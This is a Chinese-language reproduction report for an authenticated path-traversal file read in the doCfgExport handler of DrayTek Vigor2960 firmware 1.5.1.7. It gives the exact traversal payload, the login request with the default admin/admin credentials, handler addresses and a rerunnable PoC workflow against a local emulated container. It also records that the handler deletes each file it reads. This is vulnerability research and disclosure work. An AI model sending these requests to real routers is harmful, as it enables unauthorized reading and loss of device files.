# VULN-cfgexport-path-traversal —— DrayTek Vigor2960 1.5.1.7 认证后 `doCfgExport` 的 `option` 参数路径穿越（任意文件读，复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=doCfgExport` 处理（handler vaddr 0x234c8 / file offset 0x1b4c8；权限门 0x1e0d4 要求管理员会话）。读 `option`；除 `ipbindmacs`、`keyword_object` 两个特殊值外，直接拼路径 `"/tmp/" + option` 后 `fopen()`，由下载 helper（vaddr 0xd740）以 `Content-Disposition: attachment; filename=<option>` 回传文件内容
- 触发机理：这条路径**没有**应用共享清洗函数（0xac80/0xad38），也**没有**应用同族 handler（`doswmbackup`、`download_auto_backup_config`）使用的安全文件名 helper（0xec50），`/`、`.`、`..` 原样到达 `fopen()`：`option=../../etc/<文件>` → `/tmp/../../etc/<文件>` → `/etc/<文件>`
- 可观察现象（对照 → 触发）：
  - 对照：`option=<不含穿越的同名文件>`（只会在 `/tmp/` 下找）→ HTTP 200，0 字节 body，正文不含 marker
  - 上下文：同一穿越 payload 不带会话 → HTTP 200 `{"response": {"status": -10, ...}}`（认证门生效）
  - 触发：`option=../../etc/rv_w1_cfgexport_target.txt` → HTTP **200**，41 字节，正文与容器内 `/fw/etc/rv_w1_cfgexport_target.txt` 逐字节一致（含本次 `REPRO_NONCE`），响应头 `Content-Disposition: attachment; filename="../../etc/rv_w1_cfgexport_target.txt"` 把穿越路径原样回显
- 证据（本目录）：
  - `evidence/VULN-cfgexport-path-traversal.pcap` —— 67 帧真实 dumpcap 抓包（sha256 `15bf1c0aaabfcd9dfeb128790b2875a5ab4ec4fae39acbd1f1883d7b6f72c062`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-cfgexport-path-traversal.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；同一 payload 无会话返回 `status -10`
- PoC 的容器内前置（`docker exec` 自备，幂等）：写 `/fw/etc/rv_w1_cfgexport_target.txt`，内容 `RVCGX-<REPRO_NONCE>-target`，作为穿越目标
- **副作用（实测）**：该 handler 在把文件流式发送后会把被读的文件删掉（本次运行后 `docker exec ... ls /fw/etc/rv_w1_cfgexport_target.txt` 报 `No such file or directory`）。因此 PoC 用自建的每轮 marker 作目标、不消耗固件自带文件；每次运行前重写 marker 保证可重复
- 特殊分支 `ipbindmacs` / `keyword_object`（各追加 `.cfg` 后缀）未测试
- 明确规定不覆盖：真机；写/删原语（本参数只做了读；删除是 handler 对导出文件自身的清理）；其他 `download_*` handler 的同类路径

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon，也不改任何 UCI 配置

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-cfgexport-path-traversal.py" \
     --target http://127.0.0.1:18096 --cve VULN-cfgexport-path-traversal \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-cfgexport-path-traversal.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-cfgexport-path-traversal.pcap`，67 帧，10 kB，sha256 `15bf1c0aaabfcd9dfeb128790b2875a5ab4ec4fae39acbd1f1883d7b6f72c062`
- 本次运行 nonce：`RV-891bfd0187535ce4ae20b033`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:02:14Z`，stopped_at=`2026-12-22T04:02:17Z`，tag=`rv-VULN-cfgexport-path-traversal-1797912134-2444970`
- 复核：`capinfos evidence/VULN-cfgexport-path-traversal.pcap`；`grep -a 'RV-891bfd0187535ce4ae20b033' evidence/VULN-cfgexport-path-traversal.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 POST + 5 个响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 20 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=doCfgExport&option=rv_w1_cfgexport_target.txt&rtick=...`（对照：无穿越） | 38 | 200，0 B |
| 48 | `action=doCfgExport&option=..%2F..%2Fetc%2Frv_w1_cfgexport_target.txt&rtick=...`，**无**会话（上下文） | 50 | 200，83 B `{"response": {"status": -10, ...}}` |
| 60 | 同上的穿越请求，带会话（触发） | 62 | 200，41 B = `/etc/rv_w1_cfgexport_target.txt` |

### 5.2 关键响应 / 日志

- 对照（`option=rv_w1_cfgexport_target.txt`，无穿越）：HTTP 200，0 字节；正文不含 marker —— 说明不做穿越只会看 `/tmp/`，`/etc/` 下的 marker 不会被返回
- 上下文（穿越 payload 无 Cookie）：HTTP 200，83 字节 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}` —— 认证门在文件打开前拒绝
- 触发（`option=../../etc/rv_w1_cfgexport_target.txt`，带会话）：HTTP 200，41 字节，正文
  `RVCGX-RV-891bfd0187535ce4ae20b033-target`（即 `/fw/etc/rv_w1_cfgexport_target.txt` 的全部内容，含本次 nonce）；
  响应头 `Content-Disposition: attachment; filename="../../etc/rv_w1_cfgexport_target.txt"`
- 触发后容器内 marker 文件已被 handler 删除（`ls` 报 `No such file or directory`），与「导出后清理」行为一致
- PoC 每次请求都带 `X-Repro-Nonce: RV-891bfd0187535ce4ae20b033`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 | `doCfgExport option=<basename>`（无穿越） | 200/500，正文不含 marker | 200，0 B，无 marker |
| 上下文 | 穿越 payload，无 Cookie | 认证拒绝 `status: -10` | 200，83 B `status: -10` |
| 触发 | `doCfgExport option=../../etc/rv_w1_cfgexport_target.txt`（带会话） | 200，正文 == `/etc` marker 全部字节，头里回显穿越路径 | 200，41 B，正文 == marker；`Content-Disposition` 含 `../../etc/...` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 需要管理员会话（PR:H）；未测低权限会话能否调用该 action
- 只动态验证了 `option`；未测 `ipbindmacs` / `keyword_object` 两个特殊分支
- 只证明了读原语；未做写/删/DoS（handler 读完后删除导出文件是它自身的行为，不是攻击者控制的删除）
- 本次穿越目标是 PoC 通过 `docker exec` 写进 `/etc` 的 marker（含本次 nonce），从而避免消耗固件自带文件；该 handler 读完后会删除被读文件（手动探测中 `option=../../etc/ipkg.conf` 返回 91 字节后该文件即被删除）；固件自带文件的字节级比对在 hunt 阶段已完成
- `evidence/VULN-cfgexport-path-traversal.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真），以及 marker 文本（含 nonce）
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-cfgexport-path-traversal.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x234c8（file offset 0x1b4c8）；下载 helper vaddr 0xd740；安全文件名 helper 0xec50（本路径未应用）；`ipbindmacs` 分支 0x10e28、`keyword_object` 分支 0x10c2c；权限门 0x1e0d4。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关 prior art：CVE-2026-129450（Vigor2960 1.5.1.6 的 `doWebBackup` option 参数，同为路径穿越/任意文件读，不同 action）；本 `doCfgExport` 未见公告
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
